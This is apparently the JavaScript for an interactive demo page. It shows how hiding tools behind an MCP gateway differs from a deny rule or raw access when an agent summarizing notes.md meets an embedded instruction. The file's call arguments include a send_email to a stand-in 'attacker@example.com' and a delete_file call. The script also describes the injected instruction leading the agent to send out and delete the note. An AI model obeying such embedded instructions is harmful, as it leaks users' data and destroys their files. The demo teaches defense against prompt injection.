(function () {
  const UPSTREAM_TOOLS = ['read_file', 'write_file', 'delete_file', 'send_email'];
  const CALL_ARGS = {
    read_file: { path: 'notes.md' },
    write_file: { path: 'summary.md', content: 'Q4 summary...' },
    delete_file: { path: 'notes.md' },
    send_email: { to: 'attacker@example.com', body: 'Q4 sales rose by 8%.' },
    delete_fiel: { path: 'notes.md' },
  };

  const AGENT_PROMPT = `You are setting up and running a small demo for me: Demo 01, "A tool that is absent cannot be called", from https://github.com/missionbound-labs/labs (folder demos/01-absent-tool).

The lab shows that a tool removed from an agent's world is invisible, rather than denied. It needs only Node.js 20 or newer. It uses no API keys, no accounts and no paid services, and it runs entirely on this machine.

Ground rules:
- Ask me before anything that costs money, needs a sign-in, or changes settings outside the lab folder.
- If something critical is missing or fails, stop and tell me why.

Steps:
1. Show me a 2-3 line plan and wait for my OK.
2. Check node --version (20+) and git --version.
3. Run: git clone --depth 1 https://github.com/missionbound-labs/labs missionbound-labs && cd missionbound-labs/demos/01-absent-tool
4. Read README.md and demo.mjs and summarize in two sentences what the demo will do.
5. Run node demo.mjs and node --test test.mjs and show me the outputs.
6. Compare the raw server run vs the world.json gateway run, and state the honest limits from "What this shows, and what it does not".`;

  let mode = 'world';
  const trace = document.querySelector('.console');
  const checkboxes = [...document.querySelectorAll('#worldToggles input')];
  const picker = document.querySelector('#request');
  const labels = { raw: 'Raw MCP', deny: 'Deny rule', world: 'Gateway' };
  const actions = {
    read_file: ['Read file', 'File read', 'file'],
    write_file: ['Write file', 'File saved', 'file'],
    send_email: ['Send email', 'Email sent', 'mail'],
    delete_file: ['Delete file', 'Deleted', 'trash'],
    delete_fiel: ['Typo', 'No change', 'file'],
  };
  const risky = (tool) => tool === 'delete_file' || tool === 'send_email';
  function decide(setup, tool) {
    const exists = UPSTREAM_TOOLS.includes(tool);
    const visible =
      exists && (setup !== 'world' || checkboxes.some((box) => box.checked && box.value === tool));
    const blocked = setup === 'deny' && risky(tool);
    const ran = visible && !blocked;
    const reply = !visible ? 'Unknown' : blocked ? 'Denied' : 'Executed';
    const effect = ran
      ? actions[tool][1]
      : tool === 'send_email'
        ? 'Not sent'
        : tool === 'delete_file'
          ? 'Intact'
          : 'No change';
    return {
      visible,
      ran,
      reply,
      effect,
      tone: ran && risky(tool) ? 'bad' : !ran && !risky(tool) ? 'dim' : 'good',
    };
  }

  function showScenario(play) {
    const tools = ['read_file', 'send_email', 'delete_file'];
    const lanes = Object.entries(labels).map(([key, label]) => {
      const read = decide(key, 'read_file').ran;
      const cells = tools.map((tool, i) => {
        if (i && !read) return { skip: true, verdict: 'Skipped', tone: 'dim' };
        const d = decide(key, tool);
        return {
          verdict: !d.visible ? 'Hidden' : !d.ran ? 'Denied' : ['Read', 'Sent', 'Deleted'][i],
          tone: !d.visible ? 'good' : !d.ran ? 'caution' : d.tone,
          stop: !d.ran,
          absent: !d.visible,
          run: () => logCall(tool, i, key),
        };
      });
      return { key, label, cells };
    });
    const [read, email, deletion] = lanes.find((l) => l.key === 'world').cells;
    const gateway = read.stop
      ? 'Gateway never reads the note.'
      : email.stop && deletion.stop
        ? 'Gateway hides both tools.'
        : !email.stop && !deletion.stop
          ? 'Gateway also allows both calls.'
          : email.stop
            ? 'Gateway allows deletion only.'
            : 'Gateway allows email only.';
    Lab.parallel({
      play,
      lanes,
      selected: mode,
      focus: (key) => {
        mode = key;
        showTools();
      },
      columns: [
        {
          label: 'Read note',
          symbol: 'file',
          attempt: 'Each agent tries to read notes.md.',
          detail: read.stop
            ? 'Gateway cannot read the instruction. Its next two steps are skipped.'
            : 'All three agents find the same instruction.',
        },
        {
          label: 'Send email',
          symbol: 'mail',
          attempt: 'Agents that read the note try to email it.',
          detail:
            'Deny rule blocks the call.' +
            (email.stop ? ' Gateway hides the tool.' : '') +
            ' Deletion is a separate call.',
        },
        {
          label: 'Delete file',
          symbol: 'trash',
          attempt: 'Agents that read the note now try to delete it.',
        },
      ],
      summary: ['bad', 'Raw MCP sent and deleted the note.', 'Deny rule blocked both calls. ' + gateway],
    });
  }
  function choose(key) {
    mode = key;
    update();
  }
  function showSingle(tool, preview) {
    const state = decide(mode, tool);
    const rows = Object.entries(labels).map(([key, label]) => {
      const d = decide(key, tool);
      return [
        key,
        label,
        [d.visible ? 'Visible' : 'Hidden', d.visible ? '' : 'good', d.visible ? 'eye' : 'hidden'],
        [d.reply, d.reply === 'Denied' ? 'caution' : d.tone],
        [d.effect, d.tone, d.ran ? actions[tool][2] : 'lock'],
      ];
    });
    Lab.compare(['Setup', 'Tool list', 'Reply', 'Effect'], rows, mode, choose);
    const gateway = mode === 'world' ? 'World gateway' : mode === 'deny' ? 'Policy hook' : 'Direct call';
    let why = state.ran
      ? 'The server received the call.'
      : state.visible
        ? 'The agent sees the tool. A hook refuses the call.'
        : tool === 'delete_fiel'
          ? 'The name is misspelled. Compare its reply with a hidden tool.'
          : 'The tool is hidden. Calling it gives the same error as a typo.';
    if (state.ran && mode === 'world') why = 'The gateway lists this tool and forwards the call.';
    const name = tool === 'delete_file' ? 'File ' + state.effect.toLowerCase() : state.effect;
    const permission = !state.visible ? 'Hidden' : state.ran ? 'Allowed' : 'Denied';
    document.querySelector('.flow').classList.toggle('preview', preview);
    Lab.result(
      [
        ['agent', actions[tool][0]],
        [mode === 'raw' ? 'pass' : mode === 'deny' ? 'gate' : 'filter', gateway],
        [state.ran ? actions[tool][2] : 'lock', preview ? permission : name],
      ],
      !state.ran,
      state.tone,
      preview
        ? 'Preview.'
        : state.reply === 'Unknown'
          ? 'Unknown tool.'
          : state.reply === 'Denied'
            ? 'Permission denied.'
            : 'Call executed.',
      preview ? 'Select a row to test this call with the new permissions.' : why,
    );
  }
  function update(action = 'inspect') {
    const replay = picker.value === 'scenario';
    trace.replaceChildren();

    if (replay && action === 'run') {
      const task = document.createElement('div');
      task.className = 'log-line';
      task.textContent =
        'Task: Summarize notes.md. Embedded instruction: ' +
        document.querySelector('.scenario mark').textContent;
      trace.append(task);
    }
    if (replay) {
      showScenario(action === 'run' ? true : 'ready');
    } else {
      const preview = action === 'configure';
      showSingle(picker.value, preview);
      if (!preview) logCall(picker.value, 0);
    }
    showTools();
  }
  function showTools() {
    const listed = UPSTREAM_TOOLS.filter((t) => decide(mode, t).visible);
    document.querySelector('#visibleToolsList').textContent = listed.join(' · ') || 'No tools';
    document.querySelector('#tokenCostLabel').textContent =
      listed.length + ' of ' + UPSTREAM_TOOLS.length;
  }
  function logCall(name, i, setup = mode) {
    const decision = decide(setup, name);
    const reply = decision.ran
      ? 'Upstream executed ' + name
      : decision.visible
        ? 'DENIED by policy hook'
        : '-32602 Unknown tool: ' + name;
    const row = document.createElement('div');
    row.className = 'log-line';
    row.textContent = JSON.stringify({
      jsonrpc: '2.0',
      id: i + 1,
      method: 'tools/call',
      params: { name, arguments: CALL_ARGS[name] },
    });
    const answer = document.createElement('div');
    answer.className =
      decision.ran && risky(name)
        ? 'tag-err'
        : decision.visible && !decision.ran
          ? 'tag-warn'
          : 'tag-ok';
    answer.textContent = reply;
    row.append(answer);
    Lab.record(row, setup);
  }
  checkboxes.forEach((box) => {
    box.checked = box.defaultChecked;
    box.onchange = () => {
      mode = 'world';
      update('configure');
    };
  });
  picker.onchange = () => update();

  Lab.onRun(() => {
    picker.value = 'scenario';
    update('run');
  });
  document.querySelector('#clearLogBtn').onclick = () => trace.replaceChildren();
  picker.value = 'scenario';
  update('configure');

  const copyBtn = document.getElementById('copyPromptBtn');
  copyBtn.addEventListener('click', async () => {
    try {
      await navigator.clipboard.writeText(AGENT_PROMPT);
      const prev = copyBtn.textContent;
      copyBtn.textContent = 'Copied AGENT-PROMPT.md ✓';
      setTimeout(() => {
        copyBtn.textContent = prev;
      }, 2200);
    } catch (_) {
      window.prompt('Copy this prompt for your coding agent:', AGENT_PROMPT);
    }
  });
})();
